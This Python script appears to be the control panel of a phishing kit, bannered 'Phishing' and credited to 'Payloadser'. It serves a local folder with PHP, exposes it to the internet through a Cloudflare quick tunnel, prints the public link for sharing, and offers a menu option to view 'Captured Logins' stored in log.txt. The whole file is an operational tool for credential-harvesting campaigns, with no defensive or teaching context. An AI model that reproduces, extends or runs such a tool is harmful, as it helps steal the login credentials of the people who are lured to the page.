import subprocess
import time
import os
import sys
import pyfiglet

# ==================================================
# ==================================================
RESET = "\033[0m"
BOLD = "\033[1m"
RED = "\033[31m"
YELLOW = "\033[33m"
GREEN = "\033[32m"
CYAN = "\033[36m"
BLUE = "\033[34m"
MAGENTA = "\033[35m"

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def show_banner():
    print(RED + "==================================================" + RESET)
    
    ascii_banner = pyfiglet.figlet_format("Phishing")
    
    colors = [RED, YELLOW, GREEN, CYAN, BLUE, MAGENTA]
    lines = ascii_banner.splitlines()
    
    for i, line in enumerate(lines):
        current_color = colors[i % len(colors)]
        print(current_color + line + RESET)
        
    print(BOLD + CYAN + "         Greate By: Payloadser" + RESET)
    print(RED + "==================================================" + RESET)

def start_server():
    clear_screen()
    show_banner()
    
    web_dir = os.getcwd() 
    print(GREEN + f"[+] Starting PHP Local Server from: {web_dir}" + RESET)

    php_process = subprocess.Popen(
        ['php', '-S', '127.0.0.1:8080'],
        cwd=web_dir,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )
    
    time.sleep(2)
    print(GREEN + "[+] PHP Local Server is running on http://127.0.0.1:8080" + RESET)
    print(YELLOW + "[*] Launching Cloudflared Tunnel... Please wait..." + RESET)
    print("-" * 50)

    try:
        tunnel_process = subprocess.Popen(
            ['cloudflared', 'tunnel', '--url', 'http://127.0.0.1:8080'],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True
        )
        
        tunnel_link_found = False
        
        while True:
            line = tunnel_process.stderr.readline()
            if not line:
                break
                
            if "trycloudflare.com" in line:
                parts = line.split()
                for part in parts:
                    if "https://" in part:
                        print("\n" + "=" * 50)
                        print(BOLD + GREEN + "[+] YOUR PUBLIC LINK IS READY:" + RESET)
                        print(BOLD + YELLOW + f"    {part}" + RESET)
                        print("=" * 50 + "\n")
                        print(CYAN + "[*] Server is running... (Press Ctrl+C to Stop)" + RESET)
                        tunnel_link_found = True
                        break
            if tunnel_link_found:
                break

        tunnel_process.wait()

    except KeyboardInterrupt:
        print("\n" + "-" * 50)
        print(RED + "[-] Stopping Services..." + RESET)
        try:
            tunnel_process.terminate()
        except:
            pass
        php_process.terminate()
        print(GREEN + "[+] Server and Tunnel stopped safely." + RESET)
        input("\nPress Enter to return to Menu...")

def view_logs():
    clear_screen()
    show_banner()
    print(YELLOW + "[*] --- Captured Login Data ---" + RESET)
    print("-" * 50)
    
    if os.path.exists("log.txt"):
        with open("log.txt", "r") as file:
            print(file.read())
    else:
        print(RED + "[!] No login data recorded yet." + RESET)
        
    print("-" * 50)
    input("\nPress Enter to return to Menu...")

def main_menu():
    while True:
        clear_screen()
        show_banner()
        print(f" [{GREEN}1{RESET}] {BLUE}Start Local Dev Environment{RESET}")
        print(f" [{GREEN}2{RESET}] {BLUE}View Captured Logins{RESET}")
        print(f" [{GREEN}3{RESET}] {RED}Exit Tool{RESET}")
        print("-" * 50)
        
        choice = input(BOLD + "Select an option : " + RESET).strip()
        
        if choice == '1':
            start_server()
        elif choice == '2':
            view_logs()
        elif choice == '3':
            print(GREEN + "\nThank you for using BeHPP Tool. Goodbye!" + RESET)
            sys.exit()
        else:
            print(RED + "\n[!] Invalid option! Please enter 1, 2 or 3." + RESET)
            time.sleep(1.5)

if __name__ == "__main__":
    main_menu()